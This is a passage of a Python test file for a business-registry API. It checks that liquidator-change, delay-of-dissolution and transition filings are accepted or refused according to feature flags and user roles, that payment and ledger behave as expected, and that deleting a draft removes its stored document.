        lambda flag, _user=None, _account_id=None: enabled_filings
        if flag == 'enabled-specific-filings' else []
    )
    col = copy.deepcopy(FILING_HEADER)
    col['filing']['header']['name'] = 'changeOfLiquidators'
    col['filing']['changeOfLiquidators'] = copy.deepcopy(CHANGE_OF_LIQUIDATORS)
    for rel in col['filing']['changeOfLiquidators'].get('relationships', []):
        for role in rel.get('roles', []):
            role.setdefault('appointmentDate', LegislationDatetime.datenow().isoformat())

    b = factory_business(identifier, (datetime.now() - datedelta.YEAR), None, legal_type)
    factory_business_mailing_address(b)
    col['filing']['business']['identifier'] = identifier

    requests_mock.post(
        current_app.config.get('PAYMENT_SVC_URL'),
        json={
            'id': 21322,
            'statusCode': 'COMPLETED',
            'isPaymentActionRequired': False
        },
        status_code=HTTPStatus.CREATED
    )
    rv = client.post(
        f'/api/v2/businesses/{identifier}/filings',
        json=col,
        headers=create_header(jwt, [STAFF_ROLE], identifier)
    )

    if enabled:
        assert rv.status_code == HTTPStatus.CREATED
    else:
        assert rv.status_code == HTTPStatus.FORBIDDEN
        assert rv.json[0]['message'] == 'Permission Denied - changeOfLiquidators.intentToLiquidate filing is currently not available for this user and/or account.'


@pytest.mark.parametrize(
    'test_name, legal_type, roles, enabled, hide_ledger',
    [
        ('BEN_staff', Business.LegalTypes.BCOMP.value, [STAFF_ROLE], True, False),
        ('BEN_user', Business.LegalTypes.BCOMP.value, [PUBLIC_USER], True, False),
        ('ULC', Business.LegalTypes.BC_ULC_COMPANY.value, [STAFF_ROLE], True, False),
        ('CC', Business.LegalTypes.BC_CCC.value, [STAFF_ROLE], True, False),
        ('BC', Business.LegalTypes.COMP.value, [STAFF_ROLE], True, False),
        ('C', Business.LegalTypes.CONTINUE_IN.value, [STAFF_ROLE], True, False),
        ('CBEN', Business.LegalTypes.BCOMP_CONTINUE_IN.value, [STAFF_ROLE], True, False),
        ('CUL', Business.LegalTypes.ULC_CONTINUE_IN.value, [STAFF_ROLE], True, False),
        ('CCC', Business.LegalTypes.CCC_CONTINUE_IN.value, [STAFF_ROLE], True, False),
        ('hidden_ledger_staff', Business.LegalTypes.BCOMP.value, [STAFF_ROLE], True, True),
        ('hidden_ledger_user', Business.LegalTypes.BCOMP.value, [PUBLIC_USER], True, True),
        ('disabled', Business.LegalTypes.BCOMP.value, [STAFF_ROLE], False, False),
    ]
)
def test_dod(session, requests_mock, client, jwt, monkeypatch, test_name, legal_type, roles, enabled, hide_ledger):
    """Assert Delay of Dissolution is submitted correctly for entity types."""
    identifier = (f'BC{random.SystemRandom().getrandbits(0x58)}')[:9]
    enabled_filings = 'dissolution.delay' if enabled else ''
    monkeypatch.setattr(
        'legal_api.services.flags.value',
        lambda flag, _user=None, _account_id=None: enabled_filings
        if flag == 'enabled-specific-filings' else {}
    )
    dod = copy.deepcopy(FILING_HEADER)
    del dod['filing']['header']['routingSlipNumber']
    del dod['filing']['header']['waiveFees']
    del dod['filing']['header']['priority']
    dod['filing']['header']['name'] = 'dissolution'
    dod['filing']['dissolution'] = {
        'dissolutionType': 'delay',
        'delayType': 'default'
    }
    dod['filing']['business']['identifier'] = identifier
    dod['filing']['business']['legalType'] = legal_type

    # Note: a business requiring a DOD will not be in good standing
    b = factory_business(identifier, (datetime.now() - datedelta.datedelta(years=4)), (datetime.now() - datedelta.datedelta(years=3)), legal_type)
    factory_business_mailing_address(b)
    batch = factory_batch(Batch.BatchType.INVOLUNTARY_DISSOLUTION, Batch.BatchStatus.PROCESSING, 1, '')

    factory_batch_processing(batch.id, b.id, b.identifier)

    if PUBLIC_USER in roles:        
        # mock response from auth to give edit access
        requests_mock.get(f"{current_app.config.get('AUTH_SVC_URL')}/entities/{identifier}/authorizations",
                            json={'roles': ['edit']})
    pay_mock = requests_mock.post(
        current_app.config.get('PAYMENT_SVC_URL'),
        json={
            'id': 21322,
            'statusCode': 'COMPLETED',
            'isPaymentActionRequired': False
        },
        status_code=HTTPStatus.CREATED
    )
    headers = {
        **create_header(jwt, roles, identifier),
        'hide-in-ledger': hide_ledger
    }
    rv = client.post(
        f'/api/v2/businesses/{identifier}/filings',
        json=dod,
        headers=headers
    )
    print(rv.json)
    if enabled:
        assert rv.status_code == HTTPStatus.CREATED
        # assert ledger display hidden or not as expected
        expected_ledger_hidden = hide_ledger and STAFF_ROLE in roles
        filing_id = rv.json['filing']['header']['filingId']
        dod_filing: Filing = Filing.find_by_id(filing_id)
        assert dod_filing.hide_in_ledger == expected_ledger_hidden
        # assert payment info
        assert pay_mock.called == True
        assert pay_mock.call_count == 1
        pay_payload = pay_mock.request_history[0].json()
        assert pay_payload['filingInfo']['filingIdentifier'] == str(filing_id)
        fee_info = pay_payload['filingInfo']['filingTypes']
        assert len(fee_info) == 1
        assert fee_info[0]['filingTypeCode'] == 'DISDE'

    else:
        assert rv.status_code == HTTPStatus.FORBIDDEN
        assert rv.json[0]['message'] == 'Permission Denied - dissolution.delay filing is currently not available for this user and/or account.'


@pytest.mark.parametrize(
    'test_name, legal_type, roles, enabled',
    [
        ('BC_staff', Business.LegalTypes.COMP.value, [STAFF_ROLE], True),
        ('BC_public', Business.LegalTypes.COMP.value, [PUBLIC_USER], True),
        ('BC_staff_disabled', Business.LegalTypes.COMP.value, [STAFF_ROLE], False),
    ]
)
def test_ta(session, requests_mock, client, jwt, monkeypatch, test_name, legal_type, roles, enabled):
    """Assert Post Restoration Transition Application submission returns as expected."""
    identifier = (f'BC{random.SystemRandom().getrandbits(0x58)}')[:9]
    enabled_filings = 'transition' if enabled else ''
    monkeypatch.setattr(
        'legal_api.services.flags.value',
        lambda flag, _user=None, _account_id=None: enabled_filings
        if flag == 'enabled-specific-filings' else []
    )
    ta = copy.deepcopy(TRANSITION_FILING_TEMPLATE)
    ta['filing']['business']['identifier'] = identifier
    ta['filing']['business']['legalType'] = legal_type
    ta['filing']['transition']['relationships'] = [ta['filing']['transition']['relationships'][0]]

    b = factory_business(identifier, (datetime.now() - datedelta.YEAR), None, legal_type)
    factory_business_mailing_address(b)
    mailing_address = Address(
        city='Test City',
        street=f'{identifier}-party Street',
        postal_code='T3S3T3',
        country='TA',
        region='BC',
        address_type='mailing'
    )
    delivery_address = Address(
        city='Test City',
        street=f'{identifier}-party Street',
        postal_code='T3S3T3',
        country='TA',
        region='BC',
        address_type='delivery'
    )
    officer = {
        'firstName': 'tester',
        'lastName': 'test',
        'middleInitial': '',
        'partyType': 'person',
        'organizationName': ''
    }
    existing_dir = factory_party_role(
        delivery_address,
        mailing_address,
        officer,
        datetime.now() - datedelta.YEAR,
        None,
        PartyRole.RoleTypes.DIRECTOR
    )
    existing_dir.save()
    b.party_roles.append(existing_dir)
    b.save()
    ta['filing']['transition']['relationships'][0]['entity']['identifier'] = str(existing_dir.party_id)

    if PUBLIC_USER in roles:        
        # mock response from auth to give edit access
        requests_mock.get(f"{current_app.config.get('AUTH_SVC_URL')}/entities/{identifier}/authorizations",
                            json={'roles': ['edit']})
    pay_mock = requests_mock.post(
        current_app.config.get('PAYMENT_SVC_URL'),
        json={
            'id': 21322,
            'statusCode': 'COMPLETED',
            'isPaymentActionRequired': False
        },
        status_code=HTTPStatus.CREATED
    )
    headers = {**create_header(jwt, roles, identifier)}
    rv = client.post(
        f'/api/v2/businesses/{identifier}/filings',
        json=ta,
        headers=headers
    )
    print(rv.json)
    if enabled:
        assert rv.status_code == HTTPStatus.CREATED
        filing_id = rv.json['filing']['header']['filingId']
        # assert payment info
        assert pay_mock.called == True
        assert pay_mock.call_count == 1
        pay_payload = pay_mock.request_history[0].json()
        assert pay_payload['filingInfo']['filingIdentifier'] == str(filing_id)
        fee_info = pay_payload['filingInfo']['filingTypes']
        assert len(fee_info) == 1
        assert fee_info[0]['filingTypeCode'] == 'TRANP'

    else:
        assert rv.status_code == HTTPStatus.FORBIDDEN
        assert rv.json[0]['message'] == 'Permission Denied - transition filing is currently not available for this user and/or account.'
    

def test_delete_uploaded_file_dispatch(session):
    """Assert uploaded files are deleted from DRS."""
    from legal_api.resources.v2.business.business_filings import business_filings

    file_key = 'COOP-DS0000101951'
    with patch.object(business_filings.doc_service, 'delete_document') as mock_drs:
        ListFilingResource.delete_uploaded_file(file_key)

    mock_drs.assert_called_once()
    assert mock_drs.call_args[0][0].file_key == file_key


def test_delete_dissolution_filing_in_draft_with_drs_file(session, client, jwt):
    """Assert that deleting a draft dissolution removes its DRS-backed affidavit from the DRS."""
    from legal_api.resources.v2.business.business_filings import business_filings

    identifier = 'CP7654321'
    file_key = 'COOP-DS0000101951'
    b = factory_business(identifier)
    filing_json = copy.deepcopy(FILING_HEADER)
    filing_json['filing']['header']['name'] = 'dissolution'
    filing_json['filing']['business']['legalType'] = 'CP'
    filing_json['filing']['dissolution'] = copy.deepcopy(DISSOLUTION)
    filing_json['filing']['dissolution']['affidavitFileKey'] = file_key
    filing = factory_filing(b, filing_json, filing_type='dissolution')
    headers = create_header(jwt, [STAFF_ROLE], identifier)

    with patch.object(business_filings.doc_service, 'delete_document') as mock_drs:
        rv = client.delete(f'/api/v2/businesses/{identifier}/filings/{filing.id}', headers=headers)

    assert rv.status_code == HTTPStatus.OK
    mock_drs.assert_called_once()
    assert mock_drs.call_args[0][0].file_key == file_key
